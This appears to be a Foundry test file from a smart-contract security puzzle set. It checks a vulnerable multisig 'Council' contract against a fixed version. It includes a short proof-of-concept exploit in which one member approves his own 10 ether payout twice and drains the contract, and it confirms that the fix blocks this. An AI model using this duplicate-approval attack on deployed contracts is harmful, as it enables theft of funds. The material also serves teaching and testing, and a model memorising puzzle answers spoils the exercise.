// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {Council} from "../src/Council.sol";
import {CouncilFixed} from "../src/CouncilFixed.sol";
interface Vm { function prank(address) external; function deal(address, uint256) external; function warp(uint256) external; }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IC { function propose(address, uint256) external returns (uint256); function approve(uint256) external; function execute(uint256) external; }
contract Puzzle021Test {
    address a = address(0xA11CE); address b = address(0xB0B); address c = address(0xCA401);
    function _deploy(bool f) internal returns (IC k) { k = f ? IC(address(new CouncilFixed{value: 10 ether}(a, b, c))) : IC(address(new Council{value: 10 ether}(a, b, c))); }
    function exploitExt(IC k) external { vm.prank(a); uint256 id = k.propose(a, 10 ether); vm.prank(a); k.approve(id); vm.prank(a); k.approve(id); vm.prank(a); k.execute(id); }
    function test_exploitWorksOnVulnerable() public { IC k = _deploy(false); this.exploitExt(k); require(a.balance == 10 ether, "one member took everything"); }
    function test_exploitFailsOnFixed() public { IC k = _deploy(true); bool ok; try this.exploitExt(k) { ok = true; } catch {} require(!ok && a.balance == 0 && address(k).balance == 10 ether, "safe"); }
    function _normal(IC k) internal { address to = address(0xD00D); vm.prank(a); uint256 id = k.propose(to, 3 ether); vm.prank(b); k.approve(id); vm.prank(c); k.approve(id); vm.prank(a); k.execute(id); require(to.balance == 3 ether, "paid"); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
}
